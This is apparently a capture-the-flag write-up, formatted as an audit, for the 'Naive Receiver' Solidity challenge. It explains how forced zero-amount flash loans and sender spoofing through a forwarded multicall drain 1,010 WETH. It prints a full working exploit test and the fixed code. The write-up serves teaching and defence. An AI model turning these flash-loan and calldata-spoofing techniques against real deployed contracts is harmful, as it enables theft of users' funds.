# Naive Receiver — Security Audit and Complete Solution

## Executive summary

The Naive Receiver challenge contains two vulnerabilities that form a complete asset-drain path. First, `NaiveReceiverPool.flashLoan` permits any caller to initiate a loan for any receiver, while `FlashLoanReceiver` authenticates only the pool performing the callback and ignores the loan initiator. Since every loan costs a fixed 1 WETH, an attacker can force ten zero-amount loans and consume all 10 WETH held by the receiver.

Second, the pool derives the effective sender of forwarded calls from the final 20 bytes of calldata. Its `multicall` implementation executes attacker-controlled inner calldata through `delegatecall`, which preserves the trusted forwarder as `msg.sender`. An attacker can therefore place an arbitrary address at the end of an inner call and have `_msgSender()` accept it as authenticated. After the forced-loan fees increase the fee receiver's deposit to 1,010 WETH, the attacker impersonates that account and withdraws the entire pool balance to the recovery address.

The exploit succeeds in one signed forwarded transaction. The hardened implementation moves flash-loan consent into the receiver and preserves the authenticated outer sender context across all multicall delegatecalls.

## Assessment details

| Field | Value |
| --- | --- |
| Challenge | Naive Receiver |
| Solidity | `0.8.25` |
| Framework | Foundry |
| Assets at risk | 1,010 WETH |
| Exploit transactions | 1 |
| Overall severity | Critical |

## Scope

### Vulnerable implementation

- [`NaiveReceiverPool.sol`](../../src/naive-receiver/NaiveReceiverPool.sol)
- [`FlashLoanReceiver.sol`](../../src/naive-receiver/FlashLoanReceiver.sol)
- [`BasicForwarder.sol`](../../src/naive-receiver/BasicForwarder.sol)
- [`Multicall.sol`](../../src/naive-receiver/Multicall.sol)

### Solution and remediation

- [`NaiveReceiver.t.sol`](../../test/naive-receiver/NaiveReceiver.t.sol) — complete exploit
- [`NaiveReceiverPool.sol`](<../../src/naive-receiver - fixed/NaiveReceiverPool.sol>) — hardened pool context handling
- [`FlashLoanReceiver.sol`](<../../src/naive-receiver - fixed/FlashLoanReceiver.sol>) — receiver-side consent
- [`Multicall.sol`](<../../src/naive-receiver - fixed/Multicall.sol>) — context-safe batching
- [`NaiveRecieverFixed.t.sol`](../../test/naive-receiver/NaiveRecieverFixed.t.sol) — remediation tests

## System model

The pool begins with 1,000 WETH and records that amount as the deployer's deposit. A sample receiver holds a separate 10 WETH. The pool implements ERC-3156 flash loans with a fixed fee of 1 WETH and credits collected fees to the deployer's deposit. It also supports meta-transactions through a trusted forwarder and exposes `multicall` for batching operations.

The forwarder verifies an EIP-712 signature over the request and appends the signer address to the target calldata. The pool recognizes calls from that trusted forwarder and treats the final 20 calldata bytes as the original sender. This convention is safe only while those bytes remain the suffix authenticated by the forwarder.

## Findings

### NR-01 — Missing initiator validation permits forced flash-loan fees

**Severity:** High  
**Impact:** Complete loss of the receiver's 10 WETH balance

`NaiveReceiverPool.flashLoan` allows the caller to select an arbitrary receiver. During the callback, the pool supplies `msg.sender` as the `initiator`, as required by the ERC-3156 flow:

```solidity
receiver.onFlashLoan(msg.sender, address(weth), amount, FIXED_FEE, data);
```

The receiver verifies that the callback caller is the configured pool, but it ignores the `initiator` argument. Pool authentication proves where the callback came from; it does not prove that the receiver consented to the loan.

Because the fee is constant, the borrowed amount can be zero. Each call moves no principal but still causes the receiver to approve and pay 1 WETH:

```solidity
pool.flashLoan(receiver, address(weth), 0, bytes(""));
```

Repeating this operation ten times exhausts the receiver. The collected fees are simultaneously added to `deposits[feeReceiver]`, preparing the second stage of the attack.

#### Recommendation

Keep the lender permissionless and enforce consent in the receiver. The fixed receiver exposes an owner-only initiation function that calls the lender from the receiver itself, then requires the callback's `initiator` to equal `address(this)`:

```solidity
function executeFlashLoan(uint256 amount, bytes calldata data) external returns (bool) {
    if (msg.sender != owner) revert Unauthorized();

    NaiveReceiverPool lender = NaiveReceiverPool(pool);
    return lender.flashLoan(this, address(lender.weth()), amount, data);
}

function onFlashLoan(address initiator, ...) external returns (bytes32) {
    // The existing pool-caller validation runs first.
    if (initiator != address(this)) revert UnauthorizedInitiator();
    // ...
}
```

The initiation function must be access-controlled. Without its owner check, an attacker could call it indirectly and recreate the same forced-fee condition.

### NR-02 — Forwarded multicall permits authenticated-sender spoofing

**Severity:** Critical  
**Impact:** Unauthorized withdrawal of the pool's full 1,010 WETH balance

For direct forwarded calls, `_msgSender()` correctly reads the signer appended by `BasicForwarder`. The assumption fails inside `multicall`:

```solidity
results[i] = Address.functionDelegateCall(address(this), data[i]);
```

The self-`delegatecall` has two security-relevant properties:

1. `msg.sender` remains the trusted forwarder.
2. `msg.data` becomes the attacker-controlled inner `data[i]`.

The pool therefore enters its trusted-forwarder branch but extracts the sender from calldata the forwarder never authenticated:

```solidity
if (msg.sender == trustedForwarder && msg.data.length >= 20) {
    return address(bytes20(msg.data[msg.data.length - 20:]));
}
```

Appending `deployer` to the inner `withdraw` call impersonates the account holding the pool deposit. The request itself can still be honestly signed by the player; the spoof occurs only after the verified outer calldata is replaced during the delegatecall.

#### Recommendation

When the outer call has a non-canonical sender context, copy its authenticated suffix into every inner delegatecall:

```solidity
bytes memory context = msg.sender == _msgSender()
    ? new bytes(0)
    : msg.data[msg.data.length - _contextSuffixLength():];

for (uint256 i = 0; i < data.length; i++) {
    results[i] = Address.functionDelegateCall(
        address(this),
        bytes.concat(data[i], context)
    );
}
```

Even if an attacker appends a forged address to `data[i]`, the authenticated signer copied from the outer call becomes the final suffix and is the address resolved by `_msgSender()`.

## Complete exploit

The attack uses eleven inner operations in one multicall:

1. Ten zero-amount flash loans charge the receiver ten fixed fees.
2. One withdrawal appends the deployer's address to spoof the fee receiver.
3. The complete multicall is signed legitimately by the player and executed through the trusted forwarder.

```solidity
function test_naiveReceiver() public checkSolvedByPlayer {
    bytes[] memory callDatas = new bytes[](11);

    for (uint256 i = 0; i < 10; i++) {
        callDatas[i] = abi.encodeCall(
            NaiveReceiverPool.flashLoan,
            (receiver, address(weth), 0, bytes(""))
        );
    }

    callDatas[10] = abi.encodePacked(
        abi.encodeCall(
            NaiveReceiverPool.withdraw,
            (WETH_IN_POOL + WETH_IN_RECEIVER, payable(recovery))
        ),
        deployer
    );

    bytes memory multicallData = abi.encodeCall(Multicall.multicall, (callDatas));

    BasicForwarder.Request memory request = BasicForwarder.Request({
        from: player,
        target: address(pool),
        value: 0,
        gas: 30_000_000,
        nonce: forwarder.nonces(player),
        data: multicallData,
        deadline: block.timestamp + 1 days
    });

    bytes32 requestHash = keccak256(
        abi.encodePacked(
            "\x19\x01",
            forwarder.domainSeparator(),
            forwarder.getDataHash(request)
        )
    );

    (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, requestHash);
    bytes memory signature = abi.encodePacked(r, s, v);

    forwarder.execute(request, signature);
}
```

The executable source is available in [`NaiveReceiver.t.sol`](../../test/naive-receiver/NaiveReceiver.t.sol).

## Attack state transition

| Stage | Receiver balance | Pool balance | Deployer deposit | Recovery balance |
| --- | ---: | ---: | ---: | ---: |
| Initial state | 10 WETH | 1,000 WETH | 1,000 WETH | 0 WETH |
| After 10 forced loans | 0 WETH | 1,010 WETH | 1,010 WETH | 0 WETH |
| After spoofed withdrawal | 0 WETH | 0 WETH | 0 WETH | 1,010 WETH |

## Remediation design

The fixed version applies defense in depth:

- **Receiver consent:** only the receiver owner can request a loan through `executeFlashLoan`.
- **Initiator binding:** callbacks are accepted only when the receiver itself initiated the loan.
- **Pool composability:** the pool remains permissionless instead of requiring every borrower to be the direct caller.
- **Context propagation:** forwarded multicalls append the verified outer sender suffix to each inner delegatecall.
- **Context consistency:** `_msgSender()`, `_msgData()`, and `_contextSuffixLength()` share the same 20-byte forwarding convention.
- **Withdrawal hardening:** withdrawals pay the authenticated sender directly rather than accepting a separate destination.

## Verification

Run the exploit against the vulnerable contracts:

```bash
forge test --match-path 'test/naive-receiver/NaiveReceiver.t.sol' -vv
```

Run the remediation regression suite:

```bash
forge test --match-path 'test/naive-receiver/NaiveRecieverFixed.t.sol' -vv
```

The regression suite verifies:

| Test | Security property |
| --- | --- |
| `test_forcedFlashLoanReverts` | A third party cannot impose a loan fee on the receiver. |
| `test_onlyOwnerCanInitiateReceiverLoan` | Unauthorized initiation fails while an owner-authorized loan succeeds. |
| `test_forwardedMulticallCannotSpoofSender` | A forged inner suffix cannot impersonate the depositor. |
| `test_forwardedMulticallPreservesAuthenticatedSender` | Legitimate signed multicalls remain functional. |
| `test_originalExploitFails` | The complete original attack chain no longer changes balances. |

## Engineering notes

- The forwarder's `execute` function returns `false` when its target call fails rather than automatically bubbling the target revert. Integrators must check the returned value.
- Authentication derived from calldata requires every component that rewrites or delegates calldata to preserve the authenticated context correctly.
- Validating only the callback caller is insufficient for callback-based protocols when an untrusted party can select the callback recipient.

## Conclusion

Neither bug alone explains the complete 1,010 WETH drain. Missing flash-loan consent moves the receiver's assets into the pool and credits them to the deployer; corrupted forwarded context then turns that credited balance into an attacker-controlled withdrawal. Treating callback authorization and meta-transaction context as separate trust boundaries prevents the full chain while retaining the intended protocol functionality.

[← Back to the challenge index](../../README.md)
